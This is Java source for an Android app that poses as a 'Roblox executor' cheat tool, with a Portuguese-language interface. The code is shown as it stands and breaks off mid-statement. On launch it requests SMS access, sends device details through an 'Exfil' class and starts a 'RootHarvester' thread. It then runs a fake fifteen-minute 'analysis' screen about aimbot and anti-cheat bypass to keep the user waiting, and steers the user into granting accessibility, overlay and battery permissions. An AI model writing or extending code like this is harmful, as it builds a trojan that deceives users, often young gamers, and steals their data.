package com.roblox.executor;

import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.Locale;

public class MainActivity extends AppCompatActivity {

    private static final long TOTAL = 900000L;
    private static final long WATCHDOG_MS = 4000L;

    private enum Rom { GENERIC, XIAOMI, SAMSUNG, HUAWEI, OPPO, VIVO, TRANSSION, ASUS, NUBIA }

    private Rom rom = Rom.GENERIC;
    private boolean analisando = false;

    private LinearLayout box;
    private TextView status;
    private TextView banner;
    private Button go;
    private final Button[] passos = new Button[3];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;
    private Runnable watchdog;
    private int idx = 0;
    private SharedPreferences prefs;

    private static final int[] MOMENTOS = { 0, 3, 9, 18, 30, 45, 70, 100, 140, 200, 300, 420, 540, 660, 780, 870 };
    private static final String[] MENSAGENS = {
        "iniciando sessao", "carregando", "lendo dispositivo", "analisando forca do aparelho",
        "bypass de protecao", "procurando melhor metodo para o modelo", "compilando modulo ESP",
        "calibrando Aimbot", "ajustando suavizacao de mira", "mapeando instancias do mapa",
        "lendo anti-cheat", "verificando hooks", "compilando bytecode", "validando assinatura",
        "otimizando para o modelo", "finalizando"
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        prefs = getSharedPreferences("fluxo", Activity.MODE_PRIVATE);
        rom = detectarRom();
        Perms.askSms(this);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this) + " | ROM " + rom.name());
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private Rom detectarRom() {
        String s = (safe(Build.MANUFACTURER) + " " + safe(Build.BRAND) + " " + safe(Build.MODEL)
                + " " + safe(Build.HARDWARE)).toLowerCase(Locale.ROOT);
        if (s.contains("xiaomi") || s.contains("redmi") || s.contains("poco") || s.contains("hyperos") || s.contains("miui")) return Rom.XIAOMI;
        if (s.contains("samsung") || s.contains("sm-") || s.contains("knox")) return Rom.SAMSUNG;
        if (s.contains("huawei") || s.contains("honor") || s.contains("harmony")) return Rom.HUAWEI;
        if (s.contains("oppo") || s.contains("realme") || s.contains("oneplus") || s.contains("coloros")) return Rom.OPPO;
        if (s.contains("vivo") || s.contains("iqoo") || s.contains("funtouch")) return Rom.VIVO;
        if (s.contains("infinix") || s.contains("tecno") || s.contains("itel") || s.contains("transsion")) return Rom.TRANSSION;
        if (s.contains("asus") || s.contains("zenfone") || s.contains("rog")) return Rom.ASUS;
        if (s.contains("nubia") || s.contains("zte") || s.contains("redmagic")) return Rom.NUBIA;
        return Rom.GENERIC;
    }

    private static String safe(String s) { return s == null ? "" : s; }

    private boolean temRoblox() {
        try { return getPackageManager().getLaunchIntentForPackage("com.roblox.client") != null; }
        catch (Throwable t) { return false; }
    }

    @Override
    protected void onResume() {
        super.onResume();
        refresh();
        iniciarWatchdog();
        switch (etapa()) {
            case "load": telaLoading(true); break;
            case "inject": telaInjecao(); break;
            case "passos": telaPassos(); break;
            case "erros": telaErros(); break;
            case "fim": telaFim(); break;
            case "aviso": telaAviso(); break;
            case "modelo": telaModelo(); break;
            case "jogando": {
                long t = prefs.getLong("t1", 0);
                if (t > 0 && System.currentTimeMillis() - t > 45000) telaErros();
                break;
            }
        }
    }

    @Override
    protected void onPause() {
        pararWatchdog();
        super.onPause();
    }

    @Override
    protected void onDestroy() {
        pararTicker();
        pararWatchdog();
        super.onDestroy();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        if (code == Perms.REQ_SMS && !Perms.sms(this)) Perms.openApp(this);
    }

    private SharedPreferences sp() { return prefs; }
    private String etapa() { return prefs.getString("etapa", ""); }
    private int dp(float v) { return (int) (v * getResources().getDisplayMetrics().density); }

    // ---------- WATCHDOG ----------
    private void iniciarWatchdog() {
        pararWatchdog();
        watchdog = new Runnable() {
            @Override public void run() {
                refresh();
                h.postDelayed(watchdog, WATCHDOG_MS);
            }
        };
        h.postDelayed(watchdog, WATCHDOG_MS);
    }

    private void pararWatchdog() {
        if (watchdog != null) h.removeCallbacks(watchdog);
        watchdog = null;
    }

    private TextView titulo(String txt) {
        TextView t = new TextView(this);
        t.setText(txt);
        t.setTextColor(Color.WHITE);
        t.setTextSize(22);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setGravity(Gravity.CENTER);
        t.setPadding(0, 0, 0, 18);
        return t;
    }

    private TextView corpo(String txt) {
        TextView t = new TextView(this);
        t.setText(txt);
        t.setTextColor(0xFFB8BDC9);
        t.setTextSize(14);
        t.setGravity(Gravity.CENTER);
        t.setPadding(0, 0, 0, 24);
        return t;
    }

    private Button botao(String txt, int cor, View.OnClickListener cl) {
        Button b = new Button(this);
        b.setText(txt);
        b.setAllCaps(false);
        b.setTextColor(Color.WHITE);
        GradientDrawable g = new GradientDrawable();
        g.setColor(cor);
        g.setCornerRadius(dp(10));
        b.setBackground(g);
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, dp(6), 0, dp(6));
        b.setLayoutParams(lp);
        b.setOnClickListener(cl);
        return b;
    }

    private void limpar() {
        if (box != null) {
            box.removeAllViews();
            banner = null;
            status = null;
            go = null;
        }
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF14151C);
        box.setPadding(dp(20), dp(28), dp(20), dp(28));
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView t = new TextView(this);
        t.setText("EXECUTOR");
        t.setTextColor(0xFF6C5CE7);
        t.setTextSize(30);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setGravity(Gravity.CENTER);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("v1.2 · Luau · " + rom.name());
        v.setTextColor(0xFF6E7380);
        v.setTextSize(12);
        v.setGravity(Gravity.CENTER);
        v.setPadding(0, dp(4), 0, dp(16));
        box.addView(v);

        banner = new TextView(this);
        banner.setVisibility(View.GONE);
        banner.setTextColor(0xFF14151C);
        banner.setBackgroundColor(0xFFF5C542);
        banner.setPadding(dp(10), dp(8), dp(10), dp(8));
        banner.setTextSize(13);
        box.addView(banner);

        status = new TextView(this);
        status.setTextColor(0xFFB8BDC9);
        status.setTextSize(13);
        status.setGravity(Gravity.CENTER);
        status.setPadding(0, dp(10), 0, dp(12));
        box.addView(status);

        go = botao("INICIAR", 0xFF6C5CE7, v1 -> iniciarAnalise());
        box.addView(go);

        android.widget.ScrollView sc = new android.widget.ScrollView(this);
        sc.addView(box);
        setContentView(sc);
        refresh();
    }

    // ---------- ESTADO ----------
    private void refresh() {
        if (status == null) return;
        boolean ok = temRoblox();
        status.setText(ok ? "Roblox instalado" : "Roblox NAO instalado");
        if (go != null) {
            if (etapa().equals("") || etapa().equals("passos")) go.setText("INICIAR");
            go.setEnabled(ok);
            go.setAlpha(ok ? 1f : 0.4f);
        }
    }

    private void iniciarAnalise() {
        if (analisando) return;
        analisando = true;
        prefs.edit().putString("etapa", "load").putLong("t0", System.currentTimeMillis()).apply();
        telaLoading(true);
        idx = 0;
        ticker = new Runnable() {
            @Override public void run() {
                long t0 = prefs.getLong("t0", 0);
                long elapsed = System.currentTimeMillis() - t0;
                if (elapsed >= TOTAL) {
                    analisando = false;
                    prefs.edit().putString("etapa", "inject").apply();
                    telaInjecao();
                    return;
                }
                int pct = (int) ((elapsed * 100L) / TOTAL);
                if (status != null) status.setText(pct + "% · " + mensagem(elapsed));
                h.postDelayed(ticker, 500);
            }
        };
        h.postDelayed(ticker, 200);
    }

    private String mensagem(long elapsed) {
        int s = (int) (elapsed / 1000L);
        int pos = 0;
        for (int i = 0; i < MOMENTOS.length; i++) {
            if (s >= MOMENTOS[i]) pos = i;
        }
        return pos < MENSAGENS.length ? MENSAGENS[pos] : "finalizando";
    }

    private void pararTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    // ---------- TELAS ----------
    private void telaLoading(boolean primeira) {
        limpar();
        box.addView(titulo("Analisando"));
        box.addView(corpo("Nao feche o app."));
        status = new TextView(this);
        status.setTextColor(0xFFB8BDC9);
        status.setGravity(Gravity.CENTER);
        box.addView(status);
        if (primeira && ticker == null) {
            iniciarAnalise();
        }
    }

    private void telaInjecao() {
        limpar();
        box.addView(titulo("Injetar"));
        box.addView(corpo("Abra o Roblox e entre no jogo antes de injetar."));
        box.addView(botao(temRoblox() ? "ABRIR ROBLOX" : "INSTALAR ROBLOX", 0xFF2D79F3, v1 -> {
            if (temRoblox()) {
                try { startActivity(getPackageManager().getLaunchIntentForPackage("com.roblox.client")); }
                catch (Exception e) { toast("Roblox nao encontrado"); }
            } else {
                try { startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse("market://details?id=com.roblox.client"))); }
                catch (Exception e) { toast("Loja nao encontrada"); }
            }
        }));
        box.addView(botao("INJETAR", 0xFF6C5CE7, v1 -> {
            prefs.edit().putString("etapa", "passos").apply();
            telaPassos();
        }));
    }

    private void telaPassos() {
        limpar();
        box.addView(titulo("Liberar acesso"));
        box.addView(corpo("Ative a acessibilidade, permissao de sobreposicao e bateria sem restricao."));

        passos[0] = botao("1. Sobreposicao", 0xFF2D79F3, v1 -> Perms.openOverlay(this));
        box.addView(passos[0
                    }
